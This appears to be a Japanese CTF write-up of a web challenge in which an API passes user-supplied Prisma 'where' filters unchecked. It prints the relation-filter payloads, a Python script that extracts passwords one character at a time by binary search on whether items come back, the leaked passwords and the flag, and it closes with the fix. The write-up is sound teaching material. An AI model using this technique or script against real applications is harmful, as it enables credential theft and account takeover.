---
title: "Prisma の絞り込みで当てる｜BSides Algiers 2k26 The Two Halves writeup"
slug: bsides-2k26-web-elden-lord-the-two-halves
date: 2026-12-19
kind: writeup
field: security
summary: "検索条件をそのまま Prisma に渡す API の問題。つながった表のパスワードで絞り込めることを使い、商品が返るかどうかを手がかりに 1 文字ずつ二分探索して、ログインするまでの記録。"
comment: "検索条件をそのまま Prisma に渡すと、つながった表のパスワードまで絞り込める。ORM を使ってても安全とは限らないんだよな。"
draft: true
status: "⏳ 2027/02/05 公開予定"
queue: 54
---

BSides Algiers 2k26 CTF の web の問題「Elden Lord: The Two Halves」の writeup。利用者の検索条件がそのまま ORM に渡るので、商品が返るかどうかだけを手がかりに、売り手のパスワードを 1 文字ずつ読み出せる。

> The Golden Order sundered Marika and Radagon, and swore their secret could never be read.
> A patient merchant's ledger will whisper it back to thee, one letter at a time.

- 接続先: `https://web-elden-lord.challenges.bsides.shellmates.club`（Elden Lord シリーズ共通。全チーム共用）
- 配布物: `dist.zip`（Express + Prisma + SQLite の「Roundtable Marketplace」のソース一式）
- タグ: なし
- フラグ: `shellmates{w3lc0m3_t0_th3_r34lm_0f_sh4d0w}`（この流れで出てきた唯一のフラグ。下の「つまずいた点」を参照）

## 最初に見たもの

商品（Item）と売り手（User）の 2 つの表がある（`prisma/schema.prisma`）。

```prisma
model User {
  email      String   @unique
  password   String
  loginScope String?
  otherHalfId Int?  @unique
  otherHalf   User? @relation("OtherHalf", fields: [otherHalfId], references: [id])
  itemsSold Item[] @relation("ItemsSold")
}

model Item {
  sellerId Int
  seller   User @relation("ItemsSold", fields: [sellerId], references: [id])
}
```

パスワードは平文で、起動ごとの乱数（`src/db.js`）。

```js
{ email: 'varre@shellmates.ctf',   ..., password: hex(8),  loginScope: 'varre' },   // 16 進 16 文字
{ email: 'radagon@shellmates.ctf', ..., password: hex(16), type: 'MONSTER_BOSS' },
{ email: 'marika@shellmates.ctf',  ..., password: hex(16), loginScope: 'marika' },  // 16 進 32 文字
...
await prisma.user.update({ where: { email: 'radagon@shellmates.ctf' }, data: { otherHalfId: id['Queen Marika'] } });
```

- Varré は商品 `ER-005`（Blood Rose Bouquet）を売っている。
- Marika は何も売っていない。ただし、商品 `ER-006` の売り手 Radagon の `otherHalf`（もう半分）が Marika。

検索の口（`src/app.js`）:

```js
app.post('/api/filter', async (req, res) => {
  const filter = req.body && req.body.filter;
  const where = (filter && typeof filter === 'object' && typeof filter.where === 'object' && filter.where) || {};
  res.json(await prisma.item.findMany({ where }));
```

利用者が送った `where` を、**そのまま** Prisma（DB を操作するライブラリ）に渡している。

## 穴

Prisma の `where` は、つながっている表の列でも絞り込める（リレーションの絞り込み）。だから「売り手のパスワードが ○○ で始まる商品」という検索が書ける。

```json
{"filter":{"where":{"seller":{"email":"varre@shellmates.ctf","password":{"startsWith":"8"}}}}}
```

- 条件が合えば `ER-005` が返る。合わなければ空の配列が返る。
- 返ってくるのは商品だけで、パスワードそのものは出ない。しかし「出る / 出ない」で 1 文字ずつ確かめられる。問題文の one letter at a time はこのこと。

Marika は商品を持たないが、Radagon を経由すれば届く。

```json
{"filter":{"where":{"seller":{"otherHalf":{"email":"marika@shellmates.ctf","password":{...}}}}}}
```

合えば `ER-006` が返る。問題名の「2 つの半分」は、この Radagon と Marika のつながりを指している。

## 解き方

本番の検索はログインが要る。使い捨てのアカウントを `/register` で作り、そのクッキーを使った。

1. リレーションの絞り込みが本番でも通ることを確かめる。

   - `{"seller":{"email":"varre@shellmates.ctf"}}` → `ER-005` だけ返る
   - `{"seller":{"otherHalf":{"email":"marika@shellmates.ctf"}}}` → `ER-006` だけ返る

2. パスワードを 1 文字ずつ求める。`startsWith` ではなく、文字列の大小比較 `gte`（以上）を使った。

   - SQLite の `LIKE`（`startsWith` の中身）は英字の大文字と小文字を区別しない。本番のパスワードが 16 進とは限らないので、区別のつく比較にした。
   - 位置ごとに、「パスワード >= 分かっている前半 + 文字 c」が成り立つ最大の c を二分探索する。印字できる 95 文字が相手で、1 文字につき 7 回ほどの問い合わせ。
   - 1 文字決まるたびに `equals`（完全一致）で確かめ、一致したら終わり。

3. 結果:

   - Varré: `8eac0bce05c74b3e`
   - Marika: `6a54a19b6643e17fa9e7677bd2e3f593`

4. それぞれ `POST /login`（JSON で `email` と `password`）でログインする。応答は `{"success":true,"scoped":"varre"}` と `{"success":true,"scoped":"marika"}`。

5. `/profile` を見る。配布物ではここに直接フラグが出るが、本番は違った。

   - **Varré の部屋**: 「Mohg が本当に仕える者の名を答えよ」という儀式の案内。

     ```
     POST /api/dynasty/audience
     Content-Type: application/json
     { "answer": "???" }
     ```

   - **Marika の部屋**: 後続の問題（Protectors、Second Dimension）のソースと `RUNBOOK.md` を落とせるリンク。フラグはない。

6. Varré のクッキーで `{"answer":"Miquella"}` を送る。Mohg が王朝を捧げた相手は Miquella（原作の設定。Varré の商品の `faction` も Mohgwyn Dynasty）。応答に `flag` と、後続の問題で使う `portalKey` が入っていた。

## スクリプトの要点と実行結果

スクリプトは `leak.py`。結果は `out.txt`、途中経過は `err.txt`、2 つの部屋のページは `prof_varre.html`・`prof_marika.html` に保存した。

オラクル（商品が 1 件でも返れば「はい」）:

```python
def q(where):
    r = subprocess.run(['curl', '-s', '-m', '20', '-b', JAR, '-X', 'POST',
                        '-H', 'Content-Type: application/json',
                        '-d', json.dumps({'filter': {'where': where}}), B + '/api/filter'],
                       capture_output=True)
    time.sleep(0.12)
    return len(json.loads(r.stdout)) > 0
```

1 文字ずつの二分探索:

```python
def leak(wrap, field='password'):
    cs = [chr(c) for c in range(32, 127)]
    pre = ''
    while True:
        if q(wrap({field: {'equals': pre}})): return pre
        lo, hi = 0, len(cs) - 1            # 値 >= pre+c となる最大の c
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if q(wrap({field: {'gte': pre + cs[mid]}})): lo = mid
            else: hi = mid - 1
        pre += cs[lo]

v = lambda c: {'seller': dict(email='varre@shellmates.ctf', **c)}
m = lambda c: {'seller': {'otherHalf': dict(email='marika@shellmates.ctf', **c)}}
```

結果（`out.txt`）:

```
varre 8eac0bce05c74b3e
marika 6a54a19b6643e17fa9e7677bd2e3f593
```

途中経過（`err.txt` の先頭。1 行ごとに 1 文字伸びる）:

```
8
8e
8ea
8eac
8eac0
```

`/api/dynasty/audience` の応答は保存していない。

## つまずいた点・学び

- **本番は配布物と違う。** 配布物は `/profile` に 2 つのフラグ（`VARRE_FLAG`、`MARIKA_FLAG`）を出すが、本番は Varré の先にもう一問（儀式の答え）があり、Marika の部屋はソースの置き場だった。Marika のページには `portal key moved to Varré` というコメントが残っている。配布物を読んで終わりにせず、本番の応答を見る。
- **フラグの帰属。** この流れで出たフラグは `shellmates{w3lc0m3_t0_th3_r34lm_0f_sh4d0w}` の 1 つだけ。応答では「Mohg の rune」として渡されるので、提出先の問題はスコアボードで確かめること。
- 最初、途中経過が見えない形でスクリプトを動かしてしまい、止まっているのか進んでいるのか分からなかった。出力をパイプで絞るとまとめて後から出る。長く回すものは、途中経過をファイルに逐次書く（`python3 -u`）。
- 共用のサーバーで、1 回の問い合わせに 1 秒ほどかかった。48 文字で 7〜8 分。16 進と決め打ちすれば 1 文字 4 回で済むが、文字の種類を決め打ちして外すと全部やり直しになる。まず広い範囲で 1〜2 文字見てから絞るのがよい。
- 利用者が送った検索条件を、そのまま ORM（DB 操作のライブラリ）に渡してはいけない。SQL の文字列をつないでいなくても、**条件の形そのもの**を相手に決めさせると、つながった表の秘密の列まで絞り込みに使える。使ってよい列を許可リストで決め、リレーションをたどる条件は落とす。
- パスワードが平文で入っていたので、漏れた値がそのままログインに使えた。
